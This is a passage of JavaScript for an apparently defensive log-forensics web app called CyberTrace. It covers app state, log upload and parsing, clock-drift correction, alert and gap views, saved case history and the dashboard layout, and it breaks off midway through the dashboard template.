/**
 * CyberTrace - Interactive Application Controller
 */
(function () {
  'use strict';

  const Data = window.CyberTraceData;
  const Engines = window.CyberTraceEngines;
  const Charts = window.CyberTraceCharts;
  const Auth = window.CyberTraceAuth;

  const TOUR_STEPS = [
    { view: 'command', title: '1/8 · Dashboard', text: 'Your main screen showing log totals, warnings, live activity, and a quick system log.' },
    { view: 'ingest', title: '2/8 · Log Reader', text: 'Upload or paste your own CSV, TXT, or JSON log files — then click “Read My Logs” to start!' },
    { view: 'time', title: '3/8 · Time Order', text: 'Move the clock sliders to fix computers with the wrong time and put events in the right order.' },
    { view: 'threats', title: '4/8 · Alerts & Map', text: 'See a simple map of how the attack moved and turn detection rules on or off.' },
    { view: 'noise', title: '5/8 · Noise Filter', text: 'Separate safe logs, cleared false alarms, and hidden attacks disguised as normal tools.' },
    { view: 'gaps', title: '6/8 · Missing Logs', text: 'Spot missing or deleted log entries and see why: Deleted by Attacker, Computer Off, Mistake, or Not Saved.' },
    { view: 'proof', title: '7/8 · Proof Check', text: 'Remove any clue to see if our conclusion still holds — or click “Test Every Clue”!' },
    { view: 'history', title: '8/8 · My History', text: 'All your checked cases are saved to your account so you can reopen them anytime you sign back in.' }
  ];

  // Application State — starts clean on Dashboard with NO logs auto-parsed!
  const state = {
    user: null,
    activeHistoryId: null,
    historySearch: '',
    historyTab: 'cases', // 'cases' | 'account'
    view: 'command',
    hasParsed: false,
    isParsing: false,
    parseProgress: 0,
    parseStepLabel: '',
    systemLogs: [],
    dataset: { caseId: 'CUSTOM-CASE', caseTitle: 'User-Parsed Log Investigation', hostProfiles: {} },
    stagedFiles: [], // queued files waiting for the user to click "Parse Staged Logs"
    stagedPreviewIdx: 0,
    pasteName: 'pasted_logs.txt',
    pasteFormat: 'AUTO',
    pasteContent: '',
    parseMode: 'replace', // 'replace' | 'append'
    files: [],
    rawEvents: [],
    fileSummaries: [],
    hostProfiles: {},
    hostCorrections: {}, // { host: driftSecToSubtract }
    timelineMode: 'normalized',
    enabledRules: new Set(Engines.ThreatDetectionEngine.rules.map((r) => r.id)),
    selectedRuleId: 'CT-R07',
    selectedEdgeId: null,
    selectedClaimFilter: 'ALL',
    removedProofIds: new Set(),
    sweepResults: {},
    ingestSearch: '',
    ingestFormatFilter: 'ALL',
    ingestFlaggedOnly: false,
    ingestPreviewFile: 0,
    threatTab: 'map',
    noiseFilter: 'false', // 'false' | 'hidden' | 'normal'
    tourActive: false,
    tourStep: 0,
    roiEvents: 50000,
    roiIncidents: 4,
    roiHourlyRate: 45,
    normResult: { events: [], movedEvents: 0, avgRankShift: 0, paradoxChecks: [], rawParadoxCount: 0, normParadoxCount: 0 },
    threatResult: {
      alerts: [], flaggedEventIds: new Set(), eventAlertMap: new Map(), ruleHitCounts: {}, noiseReductionPct: 0,
      noiseStats: { totalNoise: 0, falseAlarmCount: 0, hiddenRiskCount: 0, pureNormalCount: 0, normalGroups: [] },
      falseAlarms: [], hiddenRisks: [],
      graph: { nodes: [], edges: [] }
    },
    gapResult: { gaps: [], hostStrips: [], causeCounts: { 'Cleared by Attacker': 0, 'Computer Offline': 0, 'Deleted by Mistake': 0, 'Not Recorded': 0 } },
    claims: [],
    evaluatedClaims: []
  };

  function esc(str) {
    return String(str == null ? '' : str)
      .replace(/&/g, '&amp;')
      .replace(/</g, '&lt;')
      .replace(/>/g, '&gt;')
      .replace(/"/g, '&quot;');
  }

  function showToast(msg) {
    const el = document.getElementById('toast');
    el.textContent = msg;
    el.classList.add('show');
    clearTimeout(showToast._timer);
    showToast._timer = setTimeout(() => el.classList.remove('show'), 3400);
  }

  function logSystem(msg, level = 'info') {
    const now = new Date();
    const ts = now.toTimeString().slice(0, 8);
    state.systemLogs.push({ ts, msg, level });
    if (state.systemLogs.length > 40) state.systemLogs.shift();
  }

  function formatOffset(sec) {
    const s = Number(sec) || 0;
    const sign = s >= 0 ? '+' : '-';
    const abs = Math.abs(s);
    const m = Math.floor(abs / 60);
    const r = abs % 60;
    return `${sign}${String(m).padStart(2, '0')}m ${String(r).padStart(2, '0')}s`;
  }

  function recomputePipeline() {
    if (!state.rawEvents.length) {
      state.normResult = { events: [], movedEvents: 0, avgRankShift: 0, paradoxChecks: [], rawParadoxCount: 0, normParadoxCount: 0 };
      state.threatResult = {
        alerts: [], flaggedEventIds: new Set(), eventAlertMap: new Map(), ruleHitCounts: {}, noiseReductionPct: 0,
        noiseStats: { totalNoise: 0, falseAlarmCount: 0, hiddenRiskCount: 0, pureNormalCount: 0, normalGroups: [] },
        falseAlarms: [], hiddenRisks: [],
        graph: { nodes: [], edges: [] }
      };
      state.gapResult = { gaps: [], hostStrips: [], causeCounts: { 'Cleared by Attacker': 0, 'Computer Offline': 0, 'Deleted by Mistake': 0, 'Not Recorded': 0 } };
      state.claims = [];
      state.evaluatedClaims = [];
      updateSidebarBadges();
      return;
    }
    state.normResult = Engines.TimeNormalizationEngine.normalize(state.rawEvents, state.hostCorrections);
    state.threatResult = Engines.ThreatDetectionEngine.detect(state.normResult.events, state.enabledRules);
    state.gapResult = Engines.LogGapDetectionEngine.detect(state.normResult.events);
    state.claims = Engines.EvidenceVerificationEngine.buildClaims(state.normResult.events, state.threatResult.alerts);
    state.evaluatedClaims = state.claims.map((c) => Engines.EvidenceVerificationEngine.evaluateClaim(c, state.removedProofIds));
    updateSidebarBadges();
  }

  function updateSidebarBadges() {
    const set = (id, txt) => { const el = document.getElementById(id); if (el) el.textContent = txt; };
    set('badge-ingest', state.rawEvents.length ? state.rawEvents.length.toLocaleString() : (state.stagedFiles.length ? `${state.stagedFiles.length} Q` : '0'));
    const bTime = document.getElementById('badge-time');
    if (bTime) {
      if (!state.hasParsed) {
        bTime.textContent = '—';
        bTime.className = 'nav-badge';
      } else {
        const paradoxLeft = state.normResult ? state.normResult.normParadoxCount : 0;
        bTime.textContent = paradoxLeft === 0 ? 'SYNCED' : `${paradoxLeft} SKEW`;
        bTime.className = `nav-badge ${paradoxLeft === 0 ? 'green' : 'amber'}`;
      }
    }
    set('badge-threats', state.hasParsed && state.threatResult ? state.threatResult.flaggedEventIds.size : '0');
    set('badge-noise', state.hasParsed && state.threatResult && state.threatResult.noiseStats ? state.threatResult.noiseStats.totalNoise.toLocaleString() : '0');
    set('badge-gaps', state.hasParsed && state.gapResult ? state.gapResult.gaps.length : '0');
    const bProof = document.getElementById('badge-proof');
    if (bProof) {
      if (!state.hasParsed) {
        bProof.textContent = 'NEW';
        bProof.className = 'nav-badge green';
      } else {
        const proven = state.evaluatedClaims.filter((c) => c.verdict === 'PROVEN').length;
        bProof.textContent = state.removedProofIds.size > 0 ? `${proven}/${state.evaluatedClaims.length}` : `${state.evaluatedClaims.length}`;
        bProof.className = `nav-badge ${state.removedProofIds.size > 0 && proven < state.evaluatedClaims.length ? 'amber' : 'green'}`;
      }
    }
    const topStatus = document.getElementById('topStatusText');
    const modeLabel = document.getElementById('sidebarModeLabel');
    const notifEl = document.getElementById('alertNotifCount');
    if (topStatus) {
      topStatus.textContent = state.hasParsed
        ? `Online (${state.rawEvents.length.toLocaleString()} logs)`
        : state.stagedFiles.length
          ? `${state.stagedFiles.length} file(s) waiting`
          : 'Online';
    }
    if (modeLabel) {
      modeLabel.textContent = state.hasParsed ? 'Active' : state.stagedFiles.length ? 'Waiting' : 'Ready';
    }
    if (notifEl) {
      const cnt = state.hasParsed && state.threatResult ? state.threatResult.flaggedEventIds.size : 0;
      notifEl.textContent = cnt > 99 ? '99+' : String(cnt);
      notifEl.style.display = cnt > 0 ? 'grid' : 'none';
    }
    const histBadge = document.getElementById('badge-history');
    if (histBadge) {
      histBadge.textContent = Auth && state.user ? String(Auth.getHistory().length) : '0';
    }
    updateUserUI();
  }

  function updateUserUI() {
    const u = state.user;
    const initials = u ? Auth.getInitials(u.name) : '--';
    const setText = (id, txt) => { const el = document.getElementById(id); if (el) el.textContent = txt; };
    setText('sidebarAvatar', initials);
    setText('topAvatar', initials);
    setText('sidebarUserName', u ? u.name : 'Not signed in');
    setText('sidebarUserRole', u ? u.role : '');
    setText('topUserName', u ? u.name.split(/\s+/)[0] : 'Account');
  }

  function formatShortDate(iso) {
    if (!iso) return '—';
    const d = new Date(iso);
    if (!Number.isFinite(d.getTime())) return '—';
    return d.toLocaleString('en-US', { month: 'short', day: 'numeric', year: 'numeric', hour: '2-digit', minute: '2-digit' });
  }

  function saveCurrentCaseToHistory(opts = {}) {
    if (!state.user || !state.hasParsed) return null;
    const provenCount = state.evaluatedClaims.filter((c) => c.verdict === 'PROVEN').length;
    const res = Auth.saveCase({
      caseId: state.dataset.caseId,
      caseTitle: state.dataset.caseTitle,
      eventCount: state.rawEvents.length,
      alertCount: state.threatResult.flaggedEventIds.size,
      gapCount: state.gapResult.gaps.length,
      provenCount,
      claimCount: state.evaluatedClaims.length,
      noisePct: state.threatResult.noiseReductionPct,
      removedProofIds: [...state.removedProofIds],
      hostCorrections: { ...state.hostCorrections },
      enabledRules: [...state.enabledRules],
      fileMeta: state.fileSummaries.map((f) => ({ name: f.name, format: f.format, count: f.count, sizeKb: f.sizeKb })),
      files: state.files.map((f) => ({ name: f.name, format: f.format, content: f.content, sizeKb: f.sizeKb }))
    }, opts.updateExisting ? state.activeHistoryId : null);

    if (res.ok) {
      state.activeHistoryId = res.entry.id;
      updateSidebarBadges();
      if (!opts.silent) {
        showToast(res.warning || (opts.auto ? 'Saved to your account history!' : 'Snapshot saved to My History!'));
      }
      logSystem(`Saved case ${res.entry.caseId} to account history.`, 'ok');
    } else if (!opts.silent) {
      showToast(res.error || 'Could not save history.');
    }
    return res;
  }

  function restoreCaseFromHistory(historyId) {
    const item = Auth.getHistory().find((h) => h.id === historyId);
    if (!item) { showToast('Saved case not found.'); return; }
    if (!item.files || !item.files.length) {
      showToast('This entry saved summary only because the original log files were too large for browser storage.');
      return;
    }

    const parsed = Engines.UniversalLogParser.parseAll(item.files);
    state.files = item.files.map((f) => ({ ...f }));
    state.rawEvents = parsed.events;
    state.fileSummaries = parsed.fileSummaries;
    state.hostProfiles = buildHostProfilesFromEvents(parsed.events);
    state.dataset = {
      caseId: item.caseId,
      caseTitle: item.caseTitle,
      hostProfiles: state.hostProfiles
    };
    state.hostCorrections = { ...(item.hostCorrections || {}) };
    state.enabledRules = new Set(item.enabledRules && item.enabledRules.length ? item.enabledRules : Engines.ThreatDetectionEngine.rules.map((r) => r.id));
    state.removedProofIds = new Set(item.removedProofIds || []);
    state.sweepResults = {};
    state.stagedFiles = [];
    state.hasParsed = parsed.events.length > 0;
    state.activeHistoryId = item.id;
    state.selectedEdgeId = null;
    state.selectedClaimFilter = 'ALL';
    recomputePipeline();
    logSystem(`Opened saved case "${item.caseTitle}" (${item.eventCount.toLocaleString()} logs).`, 'ok');
    showToast(`Opened saved case: ${item.caseId}`);
    navigate('command');
  }

  function resetWorkspaceMemory() {
    state.hasParsed = false;
    state.isParsing = false;
    state.activeHistoryId = null;
    state.stagedFiles = [];
    state.files = [];
    state.rawEvents = [];
    state.fileSummaries = [];
    state.hostProfiles = {};
    state.hostCorrections = {};
    state.removedProofIds = new Set();
    state.sweepResults = {};
    state.pasteContent = '';
    state.selectedEdgeId = null;
    state.selectedClaimFilter = 'ALL';
    state.systemLogs = [];
    state.dataset = { caseId: 'CUSTOM-CASE', caseTitle: 'User-Parsed Log Investigation', hostProfiles: {} };
    recomputePipeline();
  }

  function showAuthScreen() {
    document.getElementById('authScreen').style.display = 'flex';
    document.getElementById('appShell').style.display = 'none';
    const err = document.getElementById('authError');
    if (err) err.style.display = 'none';
  }

  function enterApp(user, welcomeMsg) {
    state.user = user;
    document.getElementById('authScreen').style.display = 'none';
    document.getElementById('appShell').style.display = 'flex';
    resetWorkspaceMemory();
    logSystem(`Signed in as ${user.name} (${user.email}).`, 'ok');
    logSystem('Log Reader, Time Order & Proof Check are ready.', 'ok');
    const histCount = Auth.getHistory().length;
    logSystem(histCount ? `Loaded ${histCount} saved investigation(s) in My History.` : 'Upload or paste your logs to start your first case.', 'info');
    state.view = 'command';
    updateSidebarBadges();
    render();
    if (welcomeMsg) showToast(welcomeMsg);
  }

  function stageSampleFiles() {
    const ds = Data.generateDataset(202608);
    state.stagedFiles = ds.files.map((f) => ({
      name: f.name,
      format: f.format,
      content: f.content,
      sizeKb: f.sizeKb,
      lines: f.content.split(/\r?\n/).filter((l) => l.trim().length > 0).length,
      isSample: true
    }));
    state.stagedPreviewIdx = 0;
    state.dataset = ds;
    logSystem(`Staged 4 sample log sources (~${ds.totalEvents.toLocaleString()} events). Ready to parse.`, 'ok');
    updateSidebarBadges();
    render();
    showToast('Added 4 sample files (~2,000 logs). Click "Read My Logs" to start!');
  }

  function buildHostProfilesFromEvents(events) {
    const known = (Data.HOST_CLOCK_PROFILES) || {};
    const map = {};
    for (const ev of events) {
      if (!map[ev.host]) {
        if (known[ev.host]) {
          map[ev.host] = { ...known[ev.host] };
        } else {
          map[ev.host] = {
            host: ev.host,
            role: ev.category || 'Parsed Host',
            ip: ev.srcIp !== '—' ? ev.srcIp : '—',
            os: ev.format,
            trueDriftSec: 0,
            rawFormat: `${ev.format} (${ev.sourceFile})`,
            sourceFile: ev.sourceFile
          };
        }
      }
    }
    return map;
  }

  function runUserParse() {
    if (!state.stagedFiles.length) {
      showToast('Add or paste at least one log file first!');
      return;
    }
    state.isParsing = true;
    state.parseProgress = 12;
    state.parseStepLabel = 'Step 1 of 5 · Reading your log files…';
    render();

    setTimeout(() => {
      const filesToParse = state.parseMode === 'append'
        ? [...state.files, ...state.stagedFiles]
        : [...state.stagedFiles];

      const parsed = Engines.UniversalLogParser.parseAll(filesToParse);
      state.files = filesToParse.map((f) => ({ ...f }));
      state.rawEvents = parsed.events;
      state.fileSummaries = parsed.fileSummaries;
      state.stagedFiles = [];
      state.parseProgress = 42;
      state.parseStepLabel = `Engine 2/5 · Normalizing timestamps for ${parsed.events.length.toLocaleString()} events…`;
      render();

      setTimeout(() => {
        const hostProfiles = buildHostProfilesFromEvents(parsed.events);
        state.hostProfiles = hostProfiles;
        const isSampleCase = Object.keys(hostProfiles).some((h) => h === 'DC-01') && Object.keys(hostProfiles).some((h) => h === 'LNX-WEB02');
        if (isSampleCase) {
          state.dataset = {
            caseId: 'CT-2026-041',
            caseTitle: 'Operation Midnight Exfil — Enterprise Intrusion Reconstruction',
            hostProfiles
          };
        } else {
          state.dataset = {
            caseId: 'CUSTOM-' + String(Math.floor(100 + Math.random() * 899)),
            caseTitle: `User-Uploaded Case (${state.fileSummaries.map((f) => f.name).slice(0, 3).join(', ')})`,
            hostProfiles
          };
        }
        // Apply known offsets only when user parsed sample files; custom hosts start at 0s so user can adjust
        if (state.parseMode === 'replace') state.hostCorrections = {};
        Object.values(hostProfiles).forEach((p) => {
          if (state.hostCorrections[p.host] === undefined) {
            state.hostCorrections[p.host] = isSampleCase && p.trueDriftSec ? p.trueDriftSec : 0;
          }
        });
        state.parseProgress = 72;
        state.parseStepLabel = 'Step 3–4 of 5 · Checking warning rules & missing logs…';
        render();

        setTimeout(() => {
          state.removedProofIds = new Set();
          state.sweepResults = {};
          state.hasParsed = parsed.events.length > 0;
          state.activeHistoryId = null;
          state.ingestPreviewFile = 0;
          recomputePipeline();
          state.isParsing = false;
          state.parseProgress = 100;
          state.parseStepLabel = 'Done!';
          logSystem(`Parsed ${state.rawEvents.length.toLocaleString()} events from ${state.fileSummaries.length} source(s).`, 'ok');
          logSystem(`Detected ${state.threatResult.flaggedEventIds.size} suspicious clue(s) & ${state.gapResult.gaps.length} log gap(s).`, state.threatResult.flaggedEventIds.size ? 'warn' : 'ok');
          logSystem(`Analysis complete. ${state.evaluatedClaims.length} proof-linked claim(s) ready for review.`, 'ok');
          if (state.hasParsed && state.user) {
            saveCurrentCaseToHistory({ auto: true, silent: true });
          }
          render();
          const errs = state.fileSummaries.filter((s) => s.error).length;
          showToast(`Read ${state.rawEvents.length.toLocaleString()} logs from ${state.fileSummaries.length} file(s)${errs ? ` (${errs} error)` : ''} — saved to My History!`);
        }, 240);
      }, 220);
    }, 180);
  }

  function clearAllLogs() {
    state.hasParsed = false;
    state.isParsing = false;
    state.stagedFiles = [];
    state.files = [];
    state.rawEvents = [];
    state.fileSummaries = [];
    state.hostProfiles = {};
    state.hostCorrections = {};
    state.removedProofIds = new Set();
    state.sweepResults = {};
    state.pasteContent = '';
    state.selectedEdgeId = null;
    state.selectedClaimFilter = 'ALL';
    state.dataset = { caseId: 'CUSTOM-CASE', caseTitle: 'User-Parsed Log Investigation', hostProfiles: {} };
    recomputePipeline();
    render();
    showToast('Cleared all staged and parsed logs.');
  }

  function renderEmptyState(engineLabel, title, desc) {
    return `
      <div class="empty-state">
        <div class="view-eyebrow">${esc(engineLabel)}</div>
        <h2>${esc(title)}</h2>
        <p>${esc(desc)}</p>
        <div style="display:flex; gap:10px; justify-content:center; flex-wrap:wrap;">
          <button class="btn btn-primary" data-nav="ingest">↑ Go to Log Reader</button>
          <button class="btn" id="emptyStageSampleBtn">＋ Try 4 Sample Files</button>
        </div>
      </div>
    `;
  }

  function downloadFile(filename, content, mime = 'text/plain') {
    const blob = new Blob([content], { type: mime });
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = filename;
    document.body.appendChild(a);
    a.click();
    a.remove();
    URL.revokeObjectURL(url);
  }

  function openEvidenceModal(eventId) {
    const ev = state.normResult.events.find((e) => e.id === eventId);
    if (!ev) return;
    const alerts = state.threatResult.eventAlertMap.get(ev.id) || [];
    const linkedClaims = state.evaluatedClaims.filter((c) => c.proofs.some((p) => p.eventId === ev.id));
    const isRemoved = state.removedProofIds.has(ev.id);

    document.getElementById('evModalTitle').textContent = `${ev.id} · ${ev.host} (${ev.format})`;
    document.getElementById('evModalBody').innerHTML = `
      <div class="grid-2 mb-16">
        <div class="card" style="padding:12px;">
          <div class="muted-label">SOURCE &amp; TIMING</div>
          <div class="small"><strong>Source File:</strong> <code>${esc(ev.sourceFile)}</code></div>
          <div class="small"><strong>Sequence ID:</strong> <code>${ev.seqId != null ? '#' + ev.seqId : 'N/A'}</code></div>
          <div class="small"><strong>Raw Timestamp:</strong> <code>${esc(ev.rawTimestamp)}</code></div>
          <div class="small"><strong>Normalized UTC:</strong> <code class="text-green">${esc(ev.normalizedIso)}</code></div>
          <div class="small"><strong>Clock Offset Applied:</strong> <code>${formatOffset(ev.appliedDriftSec)}</code></div>
        </div>
        <div class="card" style="padding:12px;">
          <div class="muted-label">INTEGRITY &amp; ENTITIES</div>
          <div class="small"><strong>Account / User:</strong> <code>${esc(ev.user)}</code></div>
          <div class="small"><strong>Source IP:</strong> <code>${esc(ev.srcIp)}</code></div>
          <div class="small"><strong>Dest IP / Port:</strong> <code>${esc(ev.dstIp)}${ev.dstPort ? ':' + ev.dstPort : ''}</code></div>
          <div class="small"><strong>Process / Service:</strong> <code>${esc(ev.process)}</code></div>
          <div class="small"><strong>Fingerprint Hash:</strong> <code class="text-cyan">${esc(ev.hash)}</code></div>
        </div>
      </div>
      ${alerts.length ? `
        <div class="mb-16">
          <div class="muted-label">MATCHED THREAT DETECTION RULES</div>
          ${alerts.map((a) => `<span class="pill pill-red" style="margin-right:6px;">${esc(a.ruleId)} · ${esc(a.mitreId)} · ${esc(a.title)}</span>`).join('')}
        </div>
      ` : ''}
      ${linkedClaims.length ? `
        <div class="mb-16">
          <div class="muted-label">FINDINGS THAT USE THIS LOG</div>
          ${linkedClaims.map((c) => `
            <div style="display:flex; justify-content:space-between; align-items:center; gap:8px; padding:8px 10px; border:1px solid var(--border); border-radius:8px; margin-bottom:6px; background:rgba(15,23,42,0.5);">
              <span class="small"><strong>${esc(c.id)}:</strong> ${esc(c.statement)}</span>
              <span class="pill ${c.verdict === 'PROVEN' ? 'pill-green' : c.verdict === 'WEAKENED' ? 'pill-amber' : 'pill-red'}">${c.verdict} (${c.confidence}%)</span>
            </div>
          `).join('')}
          <button class="btn btn-sm ${isRemoved ? 'btn-success' : 'btn-danger'}" id="modalToggleProofBtn" data-ev-id="${esc(ev.id)}">
            ${isRemoved ? '↩ Restore This Proof Record' : '⊗ Remove Proof & Re-Test Findings'}
          </button>
        </div>
      ` : ''}
      <div class="muted-label">ORIGINAL RAW LOG RECORD (UNMODIFIED SOURCE)</div>
      <div class="code-box">${esc(ev.rawLine)}</div>
    `;

    const toggleBtn = document.getElementById('modalToggleProofBtn');
    if (toggleBtn) {
      toggleBtn.onclick = () => {
        toggleProofRemoval(ev.id);
        openEvidenceModal(ev.id);
      };
    }
    document.getElementById('evidenceModal').classList.add('open');
  }

  function toggleProofRemoval(eventId) {
    if (state.removedProofIds.has(eventId)) {
      state.removedProofIds.delete(eventId);
      showToast(`Restored ${eventId} — findings re-evaluated.`);
    } else {
      state.removedProofIds.add(eventId);
      showToast(`Removed ${eventId} — live counterfactual check updated!`);
    }
    recomputePipeline();
    render();
  }

  // =========================================================================
  // View Renderers
  // =========================================================================
  function renderTourBanner() {
    if (!state.tourActive) return '';
    const step = TOUR_STEPS[state.tourStep];
    return `
      <div class="tour-banner no-print">
        <div>
          <span class="pill pill-violet" style="margin-right:8px;">GUIDED TOUR · ${esc(step.title)}</span>
          <span class="small" style="color:#fff;">${esc(step.text)}</span>
        </div>
        <div style="display:flex; gap:6px;">
          ${state.tourStep > 0 ? `<button class="btn btn-sm" data-tour-move="-1">← Back</button>` : ''}
          ${state.tourStep < TOUR_STEPS.length - 1
            ? `<button class="btn btn-sm btn-primary" data-tour-move="1">Next Stop →</button>`
            : `<button class="btn btn-sm btn-success" data-tour-end="1">Finish Tour ✓</button>`}
          <button class="btn btn-sm btn-ghost" data-tour-end="1">✕</button>
        </div>
      </div>
    `;
  }

  function renderCommandCenter() {
    const nr = state.normResult;
    const tr = state.threatResult;
    const gr = state.gapResult;
    const provenCount = state.evaluatedClaims.filter((c) => c.verdict === 'PROVEN').length;
    const stats = {
      totalEvents: state.rawEvents.length,
      paradoxFixed: nr.paradoxChecks.length - nr.normParadoxCount,
      alertCount: tr.flaggedEventIds.size,
      noiseCut: tr.noiseReductionPct,
      gapCount: gr.gaps.length,
      provenCount,
      claimCount: state.evaluatedClaims.length
    };

    const challenges = [
      { num: 'PROBLEM 1', title: 'Logs in Different Places', prob: 'Clues sit in different files and formats.', sol: '→ Step 1: Log Reader (CSV, TXT, JSON)', nav: 'ingest' },
      { num: 'PROBLEM 2', title: 'Wrong Time Order', prob: 'Each computer clock can be off by minutes.', sol: '→ Step 2: Time Order (Fixes Clocks)', nav: 'time' },
      { num: 'PROBLEM 3', title: 'Too Much Noise', prob: 'Real attacks hide inside thousands of normal logs.', sol: '→ Step 3: Alerts & Map (Finds Danger)', nav: 'threats' },
      { num: 'PROBLEM 4', title: 'Missing Records', prob: 'Some logs were never saved or got deleted.', sol: '→ Step 4: Missing Logs (Spots Gaps)', nav: 'gaps' },
      { num: 'PROBLEM 5', title: 'Unproven Answers', prob: 'Every claim needs real proof behind it.', sol: '→ Step 5: Proof Check (Test Each Clue)', nav: 'proof' }
    ];

    const activeEvidenceCount = state.evaluatedClaims.reduce((s, c) => s + c.activeProofs.length, 0);
    const integrityPct = state.hasParsed
      ? (state.rawEvents.length ? Math.max(0, Math.round((1 - state.gapResult.gaps.length / Math.max(12, state.rawEvents.length / 20)) * 1000) / 10) : 100)
      : 100;
    const recentAlerts = tr.alerts.slice(-4).reverse();

    const sparkTotal = state.hasParsed ? [12, 18, 15, 28, 34, 31, 48, 56] : [4, 5, 4, 5, 4, 5, 4, 4];
    const sparkSusp = state.hasParsed ? [2, 1, 5, 3, 9, 6, 12, Math.max(4, tr.flaggedEventIds.size % 18)] : [2, 2, 2, 3, 2, 2, 2, 2];
    const sparkEvd = state.hasParsed ? [3, 5, 8, 9, 12, 14, 15, Math.max(4, activeEvidenceCount)] : [2, 3, 2, 3, 2, 3, 2, 2];
    const sparkInt = state.hasParsed ? [99, 98, 98, 95, 96, 94, integrityPct, integrityPct] : [100, 100, 100, 100, 100, 100, 100, 100];

    return `
      <!-- Welcome Hero Banner with Fingerprint & Laptop Art -->
      <section class="welcome-banner">
        <div class="welcome-left">
          <div class="welcome-accent-bar"></div>
          <div>
            <h1>Welcome, ${esc(state.user ? state.user.name.split(/\s+/)[0] : 'Investigator')}.</h1>
            <div class="welcome-sub">Explore. Analyze. Uncover the Truth.</div>
            <div class="welcome-actions">
              <button class="btn btn-primary btn-sm" data-nav="ingest">${state.hasParsed ? '↑ Add More Logs' : '↑ Upload or Paste Logs'}</button>
              ${!state.hasParsed ? `<button class="btn btn-sm" id="dashStageSampleBtn">＋ Try 4 Sample Files</button>` : `<button class="btn btn-sm" id="btnDashSaveHistory">Save to History</button>`}
              <button class="btn btn-sm" data-nav="history">My History (${Auth.getHistory().length})</button>
            </div>
          </div>
        </div>
        <div class="welcome-art">${Charts.renderWelcomeArt()}</div>
      </section>

      <!-- 4 Colored-Glow KPI Cards (Blue, Red, Purple, Green) -->
      <div class="grid-4 mb-16">
        <div class="hud-kpi-card" style="--kpi-color:#38bdf8; --kpi-border:rgba(56,189,248,0.34); --kpi-shadow:rgba(59,130,246,0.18); --kpi-delta:#34d399; --kpi-bg:linear-gradient(145deg, rgba(16,32,68,0.72), rgba(14,24,48,0.62));">
          <div class="hud-kpi-icon">
            <svg width="22" height="22" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M22 19a2 2 0 0 1-2 2H4a2 2 0 0 1-2-2V5a2 2 0 0 1 2-2h5l2 3h9a2 2 0 0 1 2 2z"/></svg>
          </div>
          <div class="hud-kpi-body">
            <div class="hud-kpi-label">Logs Checked</div>
            <div class="hud-kpi-value">${state.rawEvents.length.toLocaleString()}</div>
            <div class="hud-kpi-delta">${state.hasParsed ? `↑ ${state.fileSummaries.length} file(s) read` : 'Waiting for logs'}</div>
          </div>
          ${Charts.renderSparkline(sparkTotal, '#38bdf8')}
        </div>

        <div class="hud-kpi-card" style="--kpi-color:#fb7185; --kpi-border:rgba(251,113,133,0.34); --kpi-shadow:rgba(244,63,94,0.16); --kpi-delta:#fb7185; --kpi-bg:linear-gradient(145deg, rgba(52,20,42,0.58), rgba(18,24,48,0.62));">
          <div class="hud-kpi-icon">
            <svg width="22" height="22" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M10.29 3.86L1.82 18a2 2 0 0 0 1.71 3h16.94a2 2 0 0 0 1.71-3L13.71 3.86a2 2 0 0 0-3.42 0z"/><line x1="12" y1="9" x2="12" y2="13"/><line x1="12" y1="17" x2="12.01" y2="17"/></svg>
          </div>
          <div class="hud-kpi-body">
            <div class="hud-kpi-label">Warning Clues</div>
            <div class="hud-kpi-value">${tr.flaggedEventIds.size}</div>
            <div class="hud-kpi-delta">${state.hasParsed ? `${tr.noiseReductionPct}% noise removed` : 'No warnings yet'}</div>
          </div>
          ${Charts.renderSparkline(sparkSusp, '#fb7185')}
        </div>

        <div class="hud-kpi-card" style="--kpi-color:#c084fc; --kpi-border:rgba(192,132,252,0.34); --kpi-shadow:rgba(168,85,247,0.16); --kpi-delta:#34d399; --kpi-bg:linear-gradient(145deg, rgba(38,22,68,0.62), rgba(16,24,48,0.62));">
          <div class="hud-kpi-icon">
            <svg width="22" height="22" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><ellipse cx="12" cy="5" rx="9" ry="3"/><path d="M21 12c0 1.66-4 3-9 3s-9-1.34-9-3"/><path d="M3 5v14c0 1.66 4 3 9 3s9-1.34 9-3V5"/></svg>
          </div>
          <div class="hud-kpi-body">
            <div class="hud-kpi-label">Saved Proofs</div>
            <div class="hud-kpi-value">${activeEvidenceCount}</div>
            <div class="hud-kpi-delta">${state.hasParsed ? `${provenCount}/${state.evaluatedClaims.length} proven` : '0 clues linked'}</div>
          </div>
          ${Charts.renderSparkline(sparkEvd, '#c084fc')}
        </div>

        <div class="hud-kpi-card" style="--kpi-color:#34d399; --kpi-border:rgba(52,211,153,0.32); --kpi-shadow:rgba(16,185,129,0.14); --kpi-delta:#34d399; --kpi-bg:linear-gradient(145deg, rgba(14,44,48,0.6), rgba(14,24,48,0.62));">
          <div class="hud-kpi-icon">
            <svg width="22" height="22" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z"/><path d="M9 12l2 2 4-4"/></svg>
          </div>
          <div class="hud-kpi-body">
            <div class="hud-kpi-label">Log Health</div>
            <div class="hud-kpi-value">${state.hasParsed ? integrityPct.toFixed(1) + '%' : '—'}</div>
            <div class="hud-kpi-delta">${state.hasParsed ? (gr.gaps.length ? `${gr.gaps.length} gap(s) found` : '↑ Healthy') : 'Ready'}</div>
          </div>
          ${Charts.renderSparkline(sparkInt, '#34d399')}
        </div>
      </div>

      <!-- Middle Row: Live Threat Activity + Incident Overview -->
      <div class="grid-dash-mid mb-16">
        <div class="card">
          <div style="display:flex; justify-content:space-between; align-items:center; gap:10px; margin-bottom:6px;">
            <h2 class="card-title" style="margin:0;"><span class="status-dot-blue"></span> Live Threat Activity</h2>
            <span class="pill pill-cyan">${state.hasParsed ? 'Fixed Time Order' : 'Waiting'}</span>
          </div>
          ${Charts.renderActivityLineChart(nr.events, tr.flaggedEventIds)}
        </div>

        <div class="card" style="display:flex; flex-direction:column; justify-content:space-between;">
          <div>
            <h2 class="card-title" style="margin-bottom:8px;">Risk Overview</h2>
            ${Charts.renderDonutChart(tr.alerts, state.rawEvents.length)}
          </div>
          <div style="display:flex; justify-content:flex-end; margin-top:8px;">
            <button class="btn btn-sm" data-nav="threats">View Details →</button>
          </div>
        </div>
      </div>

      <!-- Bottom Row: Recent Security Events + System Log -->
      <div class="grid-dash-bot mb-16">
